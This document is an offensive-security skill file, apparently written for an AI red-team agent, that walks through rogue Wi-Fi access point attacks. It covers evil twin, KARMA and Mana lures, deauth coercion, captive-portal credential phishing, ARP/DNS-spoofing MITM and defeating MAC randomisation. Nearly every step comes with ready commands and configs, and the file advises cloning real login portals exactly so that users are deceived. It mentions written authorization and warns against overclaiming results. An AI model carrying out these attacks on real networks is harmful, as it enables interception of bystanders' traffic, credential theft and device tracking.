---
name: offensive-evil-twin
description: 'Stands up a rogue 802.11 access point to lure clients off (or instead of) the
  legitimate network and intercept them — the Evil Twin / KARMA / Mana family. Covers rogue-AP
  construction with hostapd-mana, wifiphisher, and airgeddon; KARMA universal probe response
  and Mana selective per-client response to defeat MAC randomization; Known-Beacons attraction;
  deauth-driven coercion of clients onto the attacker AP; captive-portal credential phishing
  (router-login, OAuth-clone, and corporate-themed portals); post-association MITM with
  bettercap/mitmproxy (DNS/ARP spoofing, HTTP proxy, cleartext and broken-pinning capture); and
  PNL-leak analysis. Encodes the honesty gate: an associated client is reach, not loot — the
  finding is the captured credential/session, and HSTS/pinning defeats most naive TLS MITM. Use
  to coerce devices onto a rogue AP, intercept traffic, or harvest credentials via portal. Activates
  for hostapd-mana, wifiphisher, airgeddon, KARMA, Mana, captive portal, and bettercap.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- evil-twin
- KARMA
- Mana
- rogue-AP
- captive-portal
- hostapd-mana
- wifiphisher
- bettercap
- ATT&CK-T1557.004
- ATT&CK-T1056.003
- ATT&CK-T1200
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557.004
- T1056.003
- T1200
- T1040
related_skills:
- offensive-wifi-recon
- offensive-deauth-disassoc
- offensive-wpa-enterprise
- offensive-wpa3-sae
---
# Offensive: Evil Twin / KARMA / Mana

## When to Use

Use this skill to stand up an access point that impersonates (or out-competes) a target
network, so clients associate to *you*, you become their gateway, and you intercept their
traffic or harvest their credentials. This is the go-to when the encryption itself is
uncrackable (patched WPA3, strong PSK) but the *humans and devices* are exploitable — and the
standard pivot when key-recovery paths dead-end. It is also the delivery mechanism for
enterprise rogue-RADIUS credential theft (see `offensive-wpa-enterprise`).

High-value targets: open/guest networks (cafe, airport, hotel), devices with broad probe
lists (KARMA/Mana), and any population that will accept a captive portal or a familiar SSID.
The classic "captive portal at the airport" pattern, scaled to the engagement.

**Authorization:** a rogue AP intercepts real users' traffic and can capture real credentials —
among the highest-impact, highest-visibility wireless techniques. Confirm in written scope the
impersonated SSID(s), the rogue-AP and captive-portal techniques, any deauth coercion, and the
scope of interception/credential capture.

## Prerequisites

- A monitor-mode + injection adapter for recon/deauth and a second interface (or radio) to host
  the AP; upstream connectivity if you are proxying real traffic.
- `hostapd-mana`, `wifiphisher`, `airgeddon`, `dnsmasq`, `bettercap`, `mitmproxy`, `iptables`.
- Harvested PNL/probe data and target ESSID(s) from `offensive-wifi-recon`.

## The Interception Gate (read first — non-negotiable)

Grounding discipline: **an associated client is reach, not loot.** Getting a device onto your
AP proves the lure worked; it does not, by itself, yield anything reportable.

**NOT a result:**
- A client associating to your rogue AP — that is a gateway position, not a credential.
- A captive portal being served — the finding is a credential *submitted*, not a page shown.
- A `bettercap` MITM session against HSTS/pinned traffic — modern TLS defeats naive interception.

**IS a result:**
- A credential submitted to your captive portal (portal capture) — show the captured field.
- An intercepted cleartext/broken-pinning session carrying secrets or tokens.
- For enterprise, a captured+cracked RADIUS credential (→ `offensive-wpa-enterprise`).

If a client connects but you capture nothing, say so — "client associated, no credential
captured." HSTS, certificate pinning, and encrypted DNS block most opportunistic MITM; do not
claim interception you did not achieve.

## Workflow

### Step 1 — Recon the lure (passive) and choose a variant
```bash
sudo airodump-ng wlan0mon -w probes --output-format pcap    # harvest ESSIDs clients probe for
```
| Variant | Mechanic | Best for |
|---------|----------|----------|
| Evil Twin | Same ESSID (+BSSID) as the legit AP | Open / known-PSK networks |
| KARMA | Answer "yes" to every probe | Older devices with broad PNLs |
| Mana | Answer selectively per client's probe list | KARMA-aware / MAC-randomizing clients |
| Known Beacons | Beacon a list of likely-known ESSIDs | When you see few probes |
| Captive Portal | Force a splash page on association | Credential phishing / payload |

### Step 2 — Open / known-PSK evil twin (hostapd + dnsmasq)
```bash
cat > /tmp/hostapd.conf <<'EOF'
interface=wlan1
driver=nl80211
ssid=CorpWiFi
hw_mode=g
channel=6
auth_algs=1
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=KnownPSK
EOF
sudo hostapd /tmp/hostapd.conf &
cat > /tmp/dnsmasq.conf <<'EOF'
interface=wlan1
dhcp-range=10.10.10.10,10.10.10.50,12h
dhcp-option=3,10.10.10.1
dhcp-option=6,10.10.10.1
address=/#/10.10.10.1
EOF
sudo dnsmasq -C /tmp/dnsmasq.conf -d
```

### Step 3 — KARMA / Mana (probe exploitation)
```bash
cat > /tmp/mana.conf <<'EOF'
interface=wlan1
ssid=Free-WiFi
hw_mode=g
channel=6
mana_loud=0
mana_macacl=0
mana_outfile=/tmp/mana.log
EOF
sudo hostapd-mana /tmp/mana.conf
# mana_loud=1 => KARMA (answer every probe). Leave 0 for Mana's per-client selective replies,
# which pick one realistic ESSID from each client's observed PNL and defeat MAC randomization.
```

### Step 4 — Known Beacons (attract without seeing probes)
```bash
eaphammer --essid-file likely_essids.txt --hostile-portal
# likely_essids.txt: common airport/cafe/hotel/office SSIDs from open intel
```

### Step 5 — Coerce clients off the legit AP (optional)
```bash
sudo aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF wlan0mon
# Combined with a stronger signal / closer position, clients reassociate to your AP.
# PMF-required APs ignore this — see offensive-deauth-disassoc.
```

### Step 6 — Captive portal / credential capture
```bash
# Turnkey portals (router-login clones, OAuth clones, corporate themes, "update required"):
sudo wifiphisher --essid CorpWiFi --noextensions --force-hostapd
sudo airgeddon        # menu: Evil Twin -> Captive Portal
# Custom Flask + iptables redirect:
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 80 -j DNAT --to-destination 10.10.10.1:8080
sudo iptables -t nat -A POSTROUTING -j MASQUERADE
python3 -m flask run --host=10.10.10.1 --port=8080
```
Mirror the real portal's HTML/CSS exactly — most users skim and never check the URL.

### Step 7 — Post-association MITM
```bash
sudo bettercap -iface wlan1 -eval "set arp.spoof.targets *; arp.spoof on; net.sniff on; http.proxy on"
sudo mitmproxy --mode transparent --showhost --ssl-insecure
```
Realistic yield without a client-installed CA: captive-portal cleartext, plain-HTTP legacy/IoT
services, apps with broken pinning, and DNS hijack of non-pinned services. HSTS/pinning blocks
the rest — do not overclaim.

### Step 8 — MAC randomization defeat (device re-identification)
```bash
sudo hcxdumptool -i wlan0mon --enable_status=15    # log probe/association metadata
# Cluster by per-SSID MAC consistency, probe sequence numbers, and IE order to re-identify
# devices across randomized MACs for targeting.
```

## Portal / MITM Reference

| Interception path | Works when | Yield |
|-------------------|-----------|-------|
| Captive-portal form | User submits creds to your page | Credentials (portal capture) |
| Cleartext HTTP | Legacy/IoT/mgmt over :80 | Creds, cookies, tokens |
| Broken TLS pinning | App accepts your cert (transparent MITM) | Session data |
| DNS hijack | Non-pinned service resolves to you | Redirect / cred harvest |
| HSTS / cert-pinned HTTPS | — | Blocked; do not claim capture |

## Validation Gate (before reporting)

1. **What did you actually capture?** A credential submitted to the portal, an intercepted
   cleartext/broken-pinning session, or a cracked enterprise credential — shown as concrete
   captured data. A mere association or a served portal is not a finding.
2. **What does the victim lose?** Account credentials, session tokens, or a domain login (via
   rogue RADIUS) → account takeover or AD foothold. Distinguish that from "traffic could be
   observed but nothing sensitive was captured."
3. **Reproducible in scope?** The rogue AP re-attracts the target client on the authorized
   SSID, the same capture path reproduces, and it stayed within scope for both the impersonated
   SSID and the interception.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Evil Twin** | A rogue AP cloning a legit ESSID (and often BSSID) so clients associate to the attacker |
| **KARMA** | Rogue AP answering every probe request — attracts devices probing for known networks |
| **Mana** | Selective per-client probe response using each client's PNL — defeats KARMA-aware defenses |
| **PNL** | Preferred Network List — the SSIDs a client remembers and probes for |
| **Captive portal** | A forced splash page used to phish credentials or deliver payloads |
| **Portal capture** | Harvesting credentials a user submits to an attacker-controlled web portal |

## Tools & Systems

- **hostapd-mana** — rogue AP with KARMA (loud) and Mana (selective) probe-response modes
- **wifiphisher / airgeddon** — turnkey evil-twin + captive-portal automation and templates
- **dnsmasq** — DHCP + wildcard DNS to make the attacker the gateway/resolver
- **bettercap / mitmproxy** — ARP/DNS spoofing, HTTP proxy, transparent TLS MITM
- **eaphammer** — Known-Beacons attraction and (for enterprise) rogue RADIUS + hostile portal
- **hcxdumptool / airodump-ng** — PNL harvesting and MAC-randomization re-identification

## Common Pitfalls

- **Calling an association a compromise.** A connected client is a gateway position — the
  finding is the captured credential/session.
- **Expecting to MITM HSTS/pinned HTTPS.** Modern TLS defeats naive interception; target
  cleartext, broken pinning, or the portal instead, and report honestly when you get nothing.
- **KARMA against modern clients.** MAC randomization + reduced probing makes universal-yes
  fire on networks the device won't join — use Mana for selectivity.
- **Loud broadcast deauth to coerce.** It trips WIPS fast and fails on PMF; prefer targeted
  coercion and a stronger signal.
- **A portal that doesn't match the real one.** Mismatched HTML/branding gets skipped — mirror
  the legitimate page exactly.
- **Ignoring PMF.** PMF-required APs block the deauth coercion step — plan the lure around
  signal/Known-Beacons instead.

## Related Skills & Chains

- **offensive-wifi-recon** — harvests the PNL/probe data and target ESSIDs that drive the lure.
- **offensive-deauth-disassoc** — the coercion that pushes clients off the legit AP onto yours.
- **offensive-wpa-enterprise** — the enterprise rogue-RADIUS attack is an evil twin with a
  RADIUS backend for credential capture.
- **offensive-wpa3-sae** — when WPA3 is uncrackable, this captive-portal pivot replaces key
  recovery.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research (SensePost's KARMA/Mana work, hostapd-mana, wifiphisher) and IEEE 802.11 management-
frame behavior.*
